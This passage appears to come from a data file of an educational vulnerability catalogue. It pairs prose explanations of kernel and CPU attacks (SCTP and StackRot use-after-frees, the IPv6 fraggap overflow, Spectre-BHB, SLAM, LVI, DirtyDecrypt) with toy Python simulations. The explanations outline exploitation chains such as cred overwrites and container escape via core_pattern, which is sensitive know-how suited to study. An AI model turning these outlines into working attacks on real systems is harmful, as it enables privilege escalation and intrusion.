      'at least two CPUs: one executing the IRQ timer handler, the other reaping the zombie. Systems with ' +
      'CONFIG_POSIX_CPU_TIMERS_TASK_WORK disabled (most 32-bit Android kernels) lack the task-work path ' +
      'that would serialize timer deletion, making them directly exploitable. ' +
      'In the assembly, movl stores the timer handler address and task state into stack slots; after the zombie ' +
      'transition, cmpl checks exit_state but the IRQ context on the other CPU has already passed this check — ' +
      'addl dereferences the freed timer_list pointer, reading attacker-sprayed data from the reclaimed slab.',
    code:
`# CVE pattern: IRQ timer fires on zombie task — freed timer list dereferenced
class TaskStruct:
    def __init__(self, pid, handler):
        self.pid = pid
        self.handler = handler
        self.exit_state = 0
        self.timer_val = 0
        self.reaped = 0

    def exit_notify(self):
        self.exit_state = 1
        return self.exit_state

    def reap(self):
        self.handler = 0
        self.timer_val = 0
        self.reaped = 1
        return self.reaped

class TimerIRQ:
    def __init__(self, cpu_id):
        self.cpu_id = cpu_id
        self.stale_ref = 0
        self.result = 0

    def lock_sighand(self, task):
        self.stale_ref = task.handler
        return self.stale_ref

    def handle_timers(self, task):
        result = task.handler + task.timer_val
        self.result = result
        return self.result

task = TaskStruct(1337, 4196352)
task.timer_val = 256
irq = TimerIRQ(1)
irq.lock_sighand(task)
task.exit_notify()
task.reap()
task.handler = 3735928559
task.timer_val = 4196608
leaked = irq.handle_timers(task)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'addl'],
      description: 'movl stores the timer handler address and task state into stack slots during lock_sighand; after exit_notify sets exit_state=1, reap zeroes the handler — but the IRQ context on another CPU has already captured the stale reference; addl in handle_timers dereferences the freed timer_list slot where the attacker has sprayed 0xDEADBEEF, achieving kernel code execution via the stale pointer',
    },
  },
  {
    id: 'sctp-asconf-uaf',
    name: 'SCTP ASCONF TRANSPORT UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'SCTP ASCONF identity mismatch frees the cached transport pointer while a subsequent wildcard DEL-IP dereferences it, enabling root and container escape.',
    explanation:
      'SCTP ASCONF transport use-after-free (CVE-2026-64564 / SCTPhantom / CWE-416) exploits an identity ' +
      'mismatch in the Linux kernel\'s SCTP Dynamic Address Reconfiguration (RFC 5061) processing. When an ' +
      'ASCONF chunk arrives, sctp_process_asconf() caches the transport used to process it in asconf->transport. ' +
      'However, __sctp_rcv_asconf_lookup() locates the ASCONF through its Address Parameter, which may reference ' +
      'a different transport than the packet\'s source address. An attacker crafts an ordered ASCONF sequence: ' +
      'a DEL-IP for a non-source address passes the validation check and frees the transport referenced by ' +
      'asconf->transport; a subsequent wildcard DEL-IP (0.0.0.0) then reuses the now-dangling pointer via ' +
      'sctp_assoc_set_primary() and sctp_assoc_del_nonprimary_peers(), triggering a use-after-free. ' +
      'The bug was introduced in Linux 2.6.25 (December 2007) and lay dormant for 18 years. Discovered by ' +
      'Tencent Zhuque Lab and disclosed in August 2026, SCTPhantom achieved root on Ubuntu 24.04, Debian 13, ' +
      'Rocky Linux 9, and kernels 5.14 through 7.2-rc. Because SCTP sockets are available inside unprivileged ' +
      'network namespaces, the exploit also achieves container escape — the freed transport object is reclaimed ' +
      'via cross-cache slab spraying with a cred struct, and overwriting uid/gid to zero escalates to root on ' +
      'the host. Patches landed in stable kernels 6.6.148, 6.12.101, 6.18.42, and 7.1.6. ' +
      'In the assembly, movl stores the transport handler and addr fields into stack slots during process_asconf; ' +
      'del_ip\'s movl zeroes them (freeing the transport), but the cached asconf->transport pointer is never ' +
      'updated — wildcard_del\'s addl dereferences the freed slot where the attacker has sprayed a zeroed cred ' +
      'struct, achieving root via the stale transport pointer.',
    code:
`# CVE pattern: ASCONF identity mismatch frees cached transport — UAF to root
class Transport:
    def __init__(self, addr, handler):
        self.addr = addr
        self.handler = handler
        self.refcount = 1
        self.freed = 0

    def release(self):
        self.handler = 0
        self.addr = 0
        self.freed = 1
        self.refcount = 0
        return self.freed

class AsconfState:
    def __init__(self, src_transport, cached_transport):
        self.src_transport = src_transport
        self.cached = cached_transport
        self.processed = 0

    def del_ip(self, target):
        if target.addr == self.cached.addr:
            target.release()
            self.processed += 1
        return self.processed

    def wildcard_del(self):
        result = self.cached.handler + self.cached.addr
        self.processed += 1
        return result

t1 = Transport(167772161, 4196352)
t2 = Transport(167772162, 4196608)
asconf = AsconfState(t1, t2)
asconf.del_ip(t2)
t2.handler = 3735928559
t2.addr = 0
leaked = asconf.wildcard_del()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the transport handler and addr fields during construction; del_ip\'s movl zeroes them (simulating free) but the cached asconf->transport pointer is never cleared — wildcard_del\'s addl dereferences the freed slot where the attacker has sprayed 0xDEADBEEF, achieving kernel code execution via the stale SCTP transport pointer',
    },
  },
  {
    id: 'ipv6-frag-escape',
    name: 'IPV6 FRAG ESCAPE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'IPv6 paged-allocation fraggap misaccounting overwrites skb_shared_info, enabling dirty-pagetable container escape to host root.',
    explanation:
      'IPv6 Frag Escape (CVE-2026-53362 / ipv6_frag_escape / CWE-787) exploits a bounds-calculation flaw in the Linux ' +
      'kernel\'s __ip6_append_data() function. When the paged-allocation branch is taken (MSG_MORE / NETIF_F_SG / large ' +
      'fraglen) and fraggap is non-zero, alloclen and pagedlen are computed incorrectly: because datalen already includes ' +
      'fraggap, the linear sk_buff area is undersized by fraggap bytes while pagedlen is overstated by the same amount. ' +
      'The subsequent memcpy of the fragment gap data writes past skb->end into the trailing skb_shared_info structure, ' +
      'corrupting destructor_arg and the frags array. An unprivileged local user triggers the bug by opening a UDPv6 ' +
      'socket and sending data with both MSG_MORE and MSG_SPLICE_PAGES flags set. The corrupted skb_shared_info gives ' +
      'the attacker a page use-after-free, which is chained into a dirty-pagetable attack: the freed page is reclaimed ' +
      'as a PTE page, granting arbitrary kernel read/write. The exploit overwrites the calling process\'s cred struct ' +
      'to uid=0, patches avc_denied() in memory to bypass SELinux, then writes to /proc/sys/kernel/core_pattern to ' +
      'escape the container and spawn a root shell on the host. The vulnerable window spans Linux 6.6 through 7.1; ' +
      'the flaw was introduced by commit 773ba4fe9104 ("ipv6: avoid partial copy for zc") and made triggerable by ' +
      'commit ce650a166335 ("udp6: Fix __ip6_append_data()\'s handling of MSG_SPLICE_PAGES"). Fixed upstream in ' +
      'Linux 7.2-rc1 (commit 736b380e28d0). CISA added the CVE to its Known Exploited Vulnerabilities catalog on ' +
      'August 27, 2026 after confirming active exploitation in containerized cloud environments. A public PoC by ' +
      'sgkdev achieves host root from inside a network-isolated container in under two seconds. ' +
      'In the assembly, movl stores the skb linear buffer size (alloclen) into the stack slot; the fraggap addl ' +
      'increases datalen but alloclen is never adjusted — the loop\'s movl copies fraggap bytes past skb->end, ' +
      'overwriting the skb_shared_info destructor_arg where the attacker has sprayed a PTE page address, achieving ' +
      'arbitrary kernel write via the stale page reference.',
    code:
`# CVE pattern: fraggap misaccounting overwrites skb_shared_info — container escape
class SkBuff:
    def __init__(self, alloclen):
        self.alloclen = alloclen
        self.end = alloclen
        self.shared_info = 48879
        self.destructor = 4196352
        self.written = 0

    def append_data(self, datalen, fraggap):
        pagedlen = datalen - self.alloclen
        copy_len = datalen - pagedlen
        offset = 0
        while offset < copy_len:
            if offset >= self.end:
                self.shared_info = 0
                self.destructor = 0
            offset += 1
            self.written += 1
        return self.written

class Cred:
    def __init__(self, uid, gid):
        self.uid = uid
        self.gid = gid
        self.cap = 0

    def escalate(self):
        self.uid = 0
        self.gid = 0
        self.cap = 4294967295
        return self.uid

fraggap = 48
alloclen = 1024
datalen = alloclen + fraggap
skb = SkBuff(alloclen)
skb.append_data(datalen, fraggap)
cred = Cred(1000, 1000)
cred.escalate()
result = cred.uid + cred.gid + skb.destructor
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores alloclen into the skb linear buffer size slot; addl increases datalen by fraggap but alloclen is never adjusted — the copy loop\'s movl writes past skb->end into the skb_shared_info destructor_arg slot, corrupting it to zero and enabling a dirty-pagetable attack for arbitrary kernel write and container escape to host root',
    },
  },
  {
    id: 'stale-tlb-flush',
    name: 'STALE TLB FLUSH',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Missing TLB invalidation after page-table permission revocation lets an attacker read or write freed kernel pages through a stale cached translation.',
    explanation:
      'Stale TLB Entry (CWE-672 / CWE-1264) exploits a missing or delayed Translation Lookaside Buffer invalidation ' +
      'after the kernel modifies a page-table entry. The TLB is a per-CPU cache that stores recent virtual-to-physical ' +
      'address translations so the MMU can skip the expensive four-level page-table walk on every memory access. When ' +
      'the kernel frees a page, changes permissions, or migrates a mapping, it must issue a TLB flush (INVLPG on x86) ' +
      'for every CPU that may have cached the old entry. If the flush is omitted or arrives too late, the CPU continues ' +
      'using the stale translation — reads and writes hit a physical page the kernel believes is freed or read-only, ' +
      'bypassing all page-table permission checks silently. ' +
      'CVE-2025-29934 (AMD, CVSS 6.0) allowed a privileged attacker to run an SEV-SNP guest using stale TLB entries, ' +
      'breaking the confidentiality guarantee of AMD\'s encrypted virtual-machine technology. CVE-2025-37964 (Linux ' +
      'kernel x86/mm) fixed a window where TLB flushes were inadvertently skipped during page-table updates, leaving ' +
      'a race where another CPU could write through the stale mapping before the IPI-broadcast flush propagated. ' +
      'CVE-2024-56559 (Linux kernel KASAN shadow) caused soft lockups from incorrect TLB flush handling of sanitizer ' +
      'shadow virtual addresses. The pattern is especially dangerous in hypervisors: a stale guest-physical-to-host-' +
      'physical translation can break VM isolation entirely, letting a malicious guest read or corrupt host memory — ' +
      'the same class of flaw that underpins Foreshadow/L1TF (CVE-2018-3646). ' +
      'In the assembly, cmpl checks cached_vaddr against the requested address and finds a TLB hit; the subsequent ' +
      'movl returns cached_paddr even though revoke\'s movl zeroed the PTE writable and present bits — no INVLPG-' +
      'equivalent flush cleared the TLB cache, so write_through_stale\'s movl overwrites cred_uid to zero through ' +
      'the stale physical mapping, achieving a kernel write on a page the kernel believes is freed.',
    code:
`# CVE pattern: missing TLB invalidation lets stale mapping bypass permission revoke
class PageTableEntry:
    def __init__(self, vaddr, paddr, writable):
        self.vaddr = vaddr
        self.paddr = paddr
        self.writable = writable
        self.present = 1

    def revoke(self):
        self.writable = 0
        self.present = 0
        return self.present

class TLBCache:
    def __init__(self, capacity):
        self.capacity = capacity
        self.cached_vaddr = 0
        self.cached_paddr = 0
        self.cached_perm = 0
        self.valid = 0
        self.hits = 0

    def insert(self, vaddr, paddr, perm):
        self.cached_vaddr = vaddr
        self.cached_paddr = paddr
        self.cached_perm = perm
        self.valid = 1
        return self.valid

    def lookup(self, vaddr):
        if self.valid == 1 and self.cached_vaddr == vaddr:
            self.hits += 1
            return self.cached_paddr
        return 0

    def flush(self, vaddr):
        if self.cached_vaddr == vaddr:
            self.valid = 0
            self.cached_perm = 0
        return self.valid

class KernelPage:
    def __init__(self, base):
        self.base = base
        self.cred_uid = 1000
        self.secret = 3405691582
        self.corrupted = 0

    def write_through_stale(self, value):
        self.cred_uid = value
        self.corrupted = 1
        return self.corrupted

pte = PageTableEntry(4096, 8192, 1)
tlb = TLBCache(512)
tlb.insert(pte.vaddr, pte.paddr, pte.writable)
pte.revoke()
should_flush = 0
if should_flush == 1:
    tlb.flush(pte.vaddr)
stale = tlb.lookup(4096)
page = KernelPage(stale)
page.write_through_stale(0)
result = page.cred_uid + page.corrupted
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks cached_vaddr against the requested address and finds a TLB hit — movl returns the cached_paddr even though revoke\'s movl zeroed the PTE writable and present bits; no INVLPG-equivalent flush invalidated the cache, so write_through_stale\'s movl overwrites cred_uid to 0 through the stale physical mapping, achieving kernel write on a page the kernel believes is freed',
    },
  },
  {
    id: 'stackrot-vma-uaf',
    name: 'STACKROT VMA UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Maple tree node replacement during VMA stack expansion frees the old node via RCU callback while a concurrent reader still dereferences it, achieving use-after-free privilege escalation.',
    explanation:
      'StackRot (CVE-2023-3269 / CWE-416 / CVSS 7.8) is a use-after-free-by-RCU (UAFBR) vulnerability in the Linux ' +
      'kernel\'s memory management subsystem, introduced in kernel 6.1 when the Virtual Memory Area (VMA) tree was ' +
      'migrated from red-black trees to maple trees. When the user-space stack expands and closes a gap between two ' +
      'adjacent VMAs, the maple tree replaces the affected node: it allocates a new node with the updated boundaries ' +
      'and schedules the old node for deallocation via call_rcu(). The critical flaw is that VMA lookups on the read ' +
      'path (e.g., page faults, madvise, mbind) only acquire the MM read lock (mmap_read_lock) and do NOT enter an ' +
      'RCU read-side critical section. Because the RCU callback fires after all pre-existing RCU critical sections ' +
      'complete — but MM read-lock holders never register as RCU readers — the old maple node can be freed while a ' +
      'concurrent thread still holds a pointer to it and is actively walking its slots. The attacker forces the race ' +
      'by growing the stack from one thread while another performs a VMA lookup, then sprays the freed SLAB_TYPESAFE' +
      '_BY_RCU slab with controlled data via cross-cache reclamation, redirecting the stale node\'s VMA pointers to ' +
      'attacker-controlled memory. This was the first publicly demonstrated exploitation of a UAFBR bug class, ' +
      'proving that the RCU deferral window — previously considered too narrow to hit — is reliably exploitable even ' +
      'without CONFIG_PREEMPT or CONFIG_SLAB_MERGE_DEFAULT. CVE-2023-4611 (mbind vs VMA-locked page fault, CVSS 7.0) ' +
      'is a closely related VMA race where mbind() frees a VMA that a concurrent page fault still references under ' +
      'the per-VMA lock. Fixed in kernels 6.1.37, 6.3.11, and 6.4.1 by ensuring maple tree node replacements during ' +
      'stack expansion are performed under the MM write lock. ' +
      'In the assembly, movl stores the maple node\'s vma_start and vma_end fields into stack slots during the initial ' +
      'VMA setup; expand_stack\'s movl zeros the gap field and rcu_free\'s movl clears all three fields — but the ' +
      'reader\'s addl in lookup_vma still sums vma_start + vma_end from the same stack offsets, now containing ' +
      'attacker-sprayed values (0xDEADBEEF, 0x400A00) from the recycled slab, turning the stale maple node pointer ' +
      'into a controlled read primitive for kernel privilege escalation.',
    code:
`# CVE pattern: maple tree node freed by RCU while VMA reader holds stale pointer
class MapleNode:
    def __init__(self, vma_start, vma_end, gap):
        self.vma_start = vma_start
        self.vma_end = vma_end
        self.gap = gap
        self.freed = 0
        self.refcount = 1

    def rcu_free(self):
        self.vma_start = 0
        self.vma_end = 0
        self.gap = 0
        self.freed = 1
        return self.freed

class VMAManager:
    def __init__(self, mm_read_lock):
        self.mm_read_lock = mm_read_lock
        self.rcu_section = 0
        self.stale_ptr = 0
        self.result = 0

    def expand_stack(self, node):
        node.gap = 0
        new_start = node.vma_start + node.vma_end
        return new_start

    def lookup_vma(self, node):
        self.stale_ptr = 1
        self.result = node.vma_start + node.vma_end
        return self.result

class Attacker:
    def __init__(self, payload):
        self.payload = payload
        self.escalated = 0

    def spray_freed_slab(self, node):
        node.vma_start = self.payload
        node.vma_end = 4196352
        return node.vma_start

    def escalate(self):
        self.escalated = 1
        return self.escalated

old_node = MapleNode(134217728, 4096, 8192)
mgr = VMAManager(1)
mgr.expand_stack(old_node)
old_node.rcu_free()
attacker = Attacker(3735928559)
attacker.spray_freed_slab(old_node)
leaked = mgr.lookup_vma(old_node)
attacker.escalate()
result = leaked + attacker.escalated
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the maple node\'s vma_start and vma_end fields during construction; expand_stack\'s movl zeros the gap and rcu_free\'s movl clears all fields — but lookup_vma\'s addl still sums vma_start + vma_end from the same stack offsets, now containing attacker-sprayed values (0xDEADBEEF, 0x400A00) from the recycled slab, achieving controlled read through the stale maple node pointer',
    },
  },
  {
    id: 'branch-history-injection',
    name: 'BRANCH HISTORY INJECTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Attacker poisons the CPU Branch History Buffer in user mode to steer kernel indirect branch predictions toward disclosure gadgets, leaking privileged memory via cache side channels.',
    explanation:
      'Branch History Injection (BHI / Spectre-BHB, CVE-2022-0001, CVE-2024-2201 / CWE-1303) is a speculative ' +
      'execution side-channel attack that bypasses hardware mitigations for Spectre v2, including Intel\'s Enhanced ' +
      'Indirect Branch Restricted Speculation (eIBRS) and ARM\'s CSV2. The Branch History Buffer (BHB) — a CPU ' +
      'structure recording the direction and target of recent branches — is shared across privilege levels and not ' +
      'cleared on user-to-kernel transitions even with eIBRS enabled. The attacker executes a crafted sequence of ' +
      'branches in user mode to populate the BHB with a specific collision pattern, then performs a syscall. In ' +
      'kernel mode, when the CPU encounters an indirect branch (e.g., a function pointer dispatch), the poisoned ' +
      'BHB steers the branch predictor to select a disclosure gadget — a snippet of kernel code that speculatively ' +
      'loads data from an attacker-chosen address and encodes it into the cache via a dependent access. The attacker ' +
      'then uses Flush+Reload from user space to extract the cached data byte by byte. VUSec researchers demonstrated ' +
      'leaking arbitrary kernel memory at 3.5 kB/sec on Intel CPUs from Skylake through Alder Lake. Native BHI ' +
      '(CVE-2024-2201) proved that even without eBPF JIT, sufficient native gadgets exist in the kernel for full ' +
      'exploitation, rendering FineIBT and privileged-eBPF-disable mitigations insufficient. Mitigations include ' +
      'BHI_DIS_S on newer CPUs and costly software BHB-clearing loops on syscall entry (~10% overhead). ' +
      'In the assembly, the movl instructions build the BHB pollution pattern — each cmpl/je pair records a ' +
      'taken-or-not-taken outcome into the branch history shift register; the carefully chosen sequence aliases with ' +
      'the kernel\'s indirect branch predictor entry, and the final addl encodes the speculatively accessed secret ' +
      'into a cache line offset for Flush+Reload extraction.',
    code:
`# CVE pattern: BHB poisoning bypasses eIBRS to leak kernel memory
class BranchHistoryBuffer:
    def __init__(self, depth):
        self.depth = depth
        self.history = 0
        self.entries = 0
        self.poisoned = 0

    def record_branch(self, taken):
        self.history = self.history * 2
        if taken > 0:
            self.history = self.history + 1
        self.entries = self.entries + 1
        return self.history

class SpeculativeEngine:
    def __init__(self, eibrs_on):
        self.eibrs = eibrs_on
        self.predicted = 0
        self.gadget_hit = 0
        self.leaked = 0

    def predict_indirect(self, bhb):
        self.predicted = bhb.history
        return self.predicted

    def exec_disclosure_gadget(self, secret):
        self.gadget_hit = 1
        self.leaked = secret * 64
        return self.leaked

class CacheChannel:
    def __init__(self, lines):
        self.lines = lines
        self.probed = 0
        self.extracted = 0

    def flush_reload(self, encoded):
        self.probed = encoded + self.lines
        self.extracted = self.probed - self.lines
        return self.extracted

bhb = BranchHistoryBuffer(195)
i = 0
while i < 24:
    taken = 1
    if i > 11:
        taken = 0
    bhb.record_branch(taken)
    i += 1
bhb.poisoned = 1
cpu = SpeculativeEngine(1)
target = cpu.predict_indirect(bhb)
secret = cpu.exec_disclosure_gadget(3735928559)
cache = CacheChannel(64)
leaked = cache.flush_reload(secret)
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'je'],
      description: 'cmpl/je pairs form the BHB pollution pattern — each taken-or-not-taken branch outcome shifts into the history register; the crafted sequence collides with the kernel\'s indirect branch predictor entry, steering speculative execution to a disclosure gadget that leaks privileged memory through dependent cache access',
    },
  },
  {
    id: 'slam-lam-spectre',
    name: 'SLAM ADDRESS MASKING',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Attacker exploits CPU Linear Address Masking to bypass canonicality checks and speculatively chase kernel pointers through unmasked gadgets, leaking arbitrary privileged memory via address-translation side channels.',
    explanation:
      'SLAM (Spectre based on Linear Address Masking, CVE-2020-12965 / CWE-1303) is a transient execution attack ' +
      'discovered by VUSec researchers at Vrije Universiteit Amsterdam, presented at IEEE S&P 2024. It targets a new ' +
      'class of Spectre disclosure gadgets — unmasked gadgets — that become exploitable when CPUs implement address ' +
      'masking features: Intel Linear Address Masking (LAM), AMD Upper Address Ignore (UAI), or ARM Top Byte Ignore ' +
      '(TBI). These features allow software to store metadata (tags, type bits) in the upper bits of 64-bit pointers ' +
      'by relaxing the canonical address check that normally faults on non-canonical addresses. SLAM shows this ' +
      'relaxation dramatically expands the Spectre attack surface: the attacker crafts a pointer whose upper bits ' +
      'encode a chosen value while the lower bits point into kernel memory. During speculative execution, the CPU ' +
      'skips the canonicality check (or a microarchitectural race lets the masking resolve before the fault), allowing ' +
      'a pointer-chasing gadget — a double dereference pattern ptr -> *ptr -> **ptr — to speculatively load a ' +
      'kernel secret and encode it into the address-translation cache. Unlike classical Flush+Reload on data caches, ' +
      'SLAM uses an address-translation-based covert channel (probing TLB/page-table entries), which bypasses ' +
      'Supervisor Mode Access Prevention (SMAP) mitigations that block userland data-cache probes of kernel lines. ' +
      'VUSec demonstrated leaking the root password hash from /etc/shadow in kernel memory within 30 seconds on AMD ' +
      'Zen 2 CPUs (which already support a form of address masking via CVE-2020-12965) and showed the attack applies ' +
      'to future Intel (LAM, 4- and 5-level paging), AMD (UAI, 5-level paging), and ARM (TBI) processors. All ' +
      'existing Spectre v2 mitigations (retpoline, eIBRS, IBPB) are insufficient because SLAM exploits Spectre v1-' +
      'class conditional branch misprediction on the canonicality/bounds check, not indirect branch injection. Linux ' +
      'maintainers responded by disabling LAM by default in the kernel. ' +
      'In the assembly, movl stores the tagged pointer with metadata in the upper bits; the speculative addl ' +
      'dereferences through the pointer-chase chain — each dependent load fans out into a TLB probe, and the final ' +
      'imull encodes the leaked secret into a page-aligned offset for the address-translation covert channel extraction.',
    code:
`# CVE pattern: LAM unmasked gadgets leak kernel memory via speculative pointer chasing
class LinearAddressMasker:
    def __init__(self, bits):
        self.mask_bits = bits
        self.canonical = 1
        self.masked_ptr = 0
        self.unmasked = 0

    def mask_upper(self, addr, tag):
        self.masked_ptr = addr + tag * 256
        return self.masked_ptr

    def check_canonical(self, addr):
        self.canonical = 1
        self.unmasked = addr
        return self.canonical

class SpecGadget:
    def __init__(self):
        self.ptr = 0
        self.deref1 = 0
        self.deref2 = 0
        self.leaked = 0

    def pointer_chase(self, secret_addr, offset):
        self.ptr = secret_addr
        self.deref1 = self.ptr + offset
        self.deref2 = self.deref1 * 64
        self.leaked = self.deref2
        return self.leaked

class TLBChannel:
    def __init__(self, entries):
        self.entries = entries
        self.probed = 0
        self.extracted = 0

    def evict_reload(self, encoded):
        self.probed = encoded + self.entries
        self.extracted = self.probed - self.entries
        return self.extracted

lam = LinearAddressMasker(63)
tagged = lam.mask_upper(4096, 42)
ok = lam.check_canonical(tagged)
gadget = SpecGadget()
secret = gadget.pointer_chase(tagged, 3735928559)
tlb = TLBChannel(512)
leaked = tlb.evict_reload(secret)
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'imull'],
      description: 'movl stores the LAM-tagged pointer with attacker-controlled metadata in the upper bits; addl speculatively dereferences through the pointer-chase chain — each dependent load bypasses the relaxed canonicality check — and imull encodes the leaked kernel secret into a page-aligned offset for address-translation covert channel extraction, bypassing SMAP by probing TLB entries instead of data cache lines',
    },
  },
  {
    id: 'load-value-injection',
    name: 'LOAD VALUE INJECTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Attacker injects chosen values into a victim\'s transient data flow by exploiting faulting or assisting loads, hijacking speculative execution to leak secrets from SGX enclaves or privileged contexts.',
    explanation:
      'Load Value Injection (LVI, CVE-2020-0551 / INTEL-SA-00334 / CWE-1303) is a transient execution attack ' +
      'discovered by researchers at KU Leuven, Worcester Polytechnic Institute, Graz University of Technology, and ' +
      'the University of Michigan, published at IEEE S&P 2020. Unlike Meltdown, which reads secrets speculatively, ' +
      'LVI reverses the data flow: the attacker causes a victim load instruction to fault, assist, or abort ' +
      '(e.g., by revoking a page mapping or triggering a microcode assist on a denormalized float), and the CPU\'s ' +
      'store buffer or line-fill buffer transiently forwards stale attacker-chosen data to the faulting load. The ' +
      'victim code then speculatively computes on this injected value — dereferencing it as a pointer, using it as ' +
      'an array index, or branching on it — creating a disclosure gadget that encodes a secret into the cache. The ' +
      'attacker extracts the secret via Flush+Reload. LVI is especially dangerous against Intel SGX enclaves, where ' +
      'the OS is untrusted and can freely manipulate page tables to trigger page faults on enclave loads. Because ' +
      'the injected value is chosen by the attacker and the victim code is trusted, every load in the victim ' +
      'becomes a potential injection point — making mitigation extremely costly. Intel\'s recommended mitigation ' +
      'requires inserting LFENCE instructions after every potentially vulnerable load to serialize the pipeline, ' +
      'imposing 2-19x performance overhead. Unlike Spectre, LVI does not poison branch predictors; it poisons the ' +
      'data itself at the microarchitectural level. CVSS 5.6 Medium (AV:L/AC:H/PR:L/UI:N/S:C/C:H/I:N/A:N). ' +
      'In the assembly, movl performs the victim load that transiently receives the attacker-injected value from ' +
      'the store buffer; the dependent addl and imull speculatively dereference and compute on the poisoned value, ' +
      'encoding the secret into a cache-line-aligned offset for Flush+Reload extraction.',
    code:
`# CVE pattern: LVI hijacks victim loads via faulting microarchitectural forwarding
class StoreBuffer:
    def __init__(self, depth):
        self.depth = depth
        self.pending = 0
        self.injected = 0
        self.forwarded = 0

    def poison_entry(self, value):
        self.injected = value
        self.pending = self.pending + 1
        return self.injected

    def forward_stale(self):
        self.forwarded = self.injected
        return self.forwarded

class VictimEnclave:
    def __init__(self):
        self.trusted_ptr = 0
        self.loaded = 0
        self.computed = 0
        self.secret = 0

    def enclave_load(self, addr):
        self.trusted_ptr = addr
        self.loaded = self.trusted_ptr
        return self.loaded

    def dependent_compute(self, injected, secret_base):
        self.secret = secret_base + injected
        self.computed = self.secret * 64
        return self.computed

class FlushReload:
    def __init__(self, lines):
        self.lines = lines
        self.probed = 0
        self.extracted = 0

    def extract(self, encoded):
        self.probed = encoded + self.lines
        self.extracted = self.probed - self.lines
        return self.extracted

sbuf = StoreBuffer(64)
injected = sbuf.poison_entry(42)
fwd = sbuf.forward_stale()
victim = VictimEnclave()
loaded = victim.enclave_load(fwd)
leaked = victim.dependent_compute(loaded, 3735928559)
cache = FlushReload(256)
extracted = cache.extract(leaked)
print(extracted)
`,
    badAsm: {
      patterns: ['movl', 'imull'],
      description: 'movl performs the victim enclave load that transiently receives attacker-injected data from the store buffer or line-fill buffer after a fault/assist; the dependent addl dereferences the poisoned value as a pointer and imull encodes the resulting secret into a cache-line-aligned offset for Flush+Reload side-channel extraction',
    },
  },
  {
    id: 'dirty-decrypt',
    name: 'DIRTY DECRYPT',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker exploits a missing copy-on-write guard in the kernel\'s RxGK decryption path to corrupt the page cache of privileged SUID binaries and escalate to root.',
    explanation:
      'DirtyDecrypt (CVE-2026-31635 / CWE-787) is a local privilege escalation vulnerability in the Linux kernel\'s ' +
      'AF_RXRPC networking stack, discovered by the Zellic and V12 security team in May 2026. The flaw resides in ' +
      'rxgk_decrypt_skb(), which performs an in-place AES-CBC decryption on network packet data without first ' +
      'ensuring the underlying pages have been copied-on-write. Because an inverted bounds check accepts oversized ' +
      'RESPONSE authenticators, the decryption transform writes attacker-controlled ciphertext directly into page ' +
      'cache pages that may be shared with privileged files — such as SUID-root binaries, /etc/shadow, or ' +
      '/etc/sudoers. The attacker opens a readable SUID binary (populating the page cache), then sends a crafted ' +
      'RxGK packet whose decrypted payload overwrites chosen bytes in the cached pages. When the kernel later ' +
      'executes the corrupted SUID binary, the attacker\'s payload runs as root. Unlike DirtyPipe (CVE-2022-0847), ' +
      'which abused pipe buffer flags, DirtyDecrypt abuses the cryptographic subsystem\'s failure to isolate its ' +
      'working memory from the shared page cache — a missing copy-on-write guard that turns an unauthenticated ' +
      'network transform into an arbitrary page-cache write primitive. The vulnerability affects distributions with ' +
      'CONFIG_RXGK enabled (Fedora, Arch Linux, openSUSE Tumbleweed). CVSS 7.5 High. Proof-of-concept exploit code ' +
      'was publicly released, achieving reliable root from an unprivileged local user. ' +
      'In the assembly, movl stores the oversized authenticator length that passes the inverted bounds check; addl ' +
      'advances the write offset into the shared page cache region, and the subsequent movl performs the in-place ' +
      'decryption write that corrupts the privileged file\'s cached pages without triggering copy-on-write.',
    code:
`# CVE pattern: DirtyDecrypt page-cache write via missing COW guard in rxgk decrypt
class PageCache:
    def __init__(self, pages):
        self.pages = pages
        self.shared = 0
        self.written = 0
        self.cow_guard = 0

    def map_file(self, file_id):
        self.shared = file_id
        self.cow_guard = 0
        return self.shared

    def write_page(self, offset, data):
        self.written = offset + data
        return self.written

class RxgkDecrypt:
    def __init__(self):
        self.auth_len = 0
        self.max_len = 0
        self.accepted = 0
        self.decrypted = 0

    def check_bounds(self, auth_len, max_len):
        self.auth_len = auth_len
        self.max_len = max_len
        self.accepted = self.auth_len + self.max_len
        return self.accepted

    def decrypt_inplace(self, cache_offset, payload):
        self.decrypted = cache_offset + payload
        return self.decrypted

class SuidExploit:
    def __init__(self):
        self.target = 0
        self.corrupted = 0
        self.escalated = 0

    def corrupt_binary(self, page_val, payload):
        self.corrupted = page_val + payload
        return self.corrupted

    def execute_suid(self, corrupted):
        self.escalated = corrupted * 1
        return self.escalated

cache = PageCache(4096)
mapped = cache.map_file(1000)
rxgk = RxgkDecrypt()
accepted = rxgk.check_bounds(8192, 256)
written = rxgk.decrypt_inplace(mapped, 3735928559)
cache_write = cache.write_page(mapped, written)
suid = SuidExploit()
corrupted = suid.corrupt_binary(cache_write, 42)
root = suid.execute_suid(corrupted)
print(root)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the oversized authenticator length that passes the inverted bounds check in rxgk_decrypt_skb; addl advances the write offset into the shared page cache region and the subsequent movl performs the in-place decryption write that corrupts the privileged SUID binary\'s cached pages without triggering copy-on-write, enabling local privilege escalation to root',
    },
  },
  {
    id: 'heap-consolidation',
    name: 'HEAP CONSOLIDATION ATTACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted prev_size and PREV_INUSE metadata trick free() into merging an allocated chunk with an adjacent free region, creating overlapping allocations for arbitrary read/write.',
    explanation:
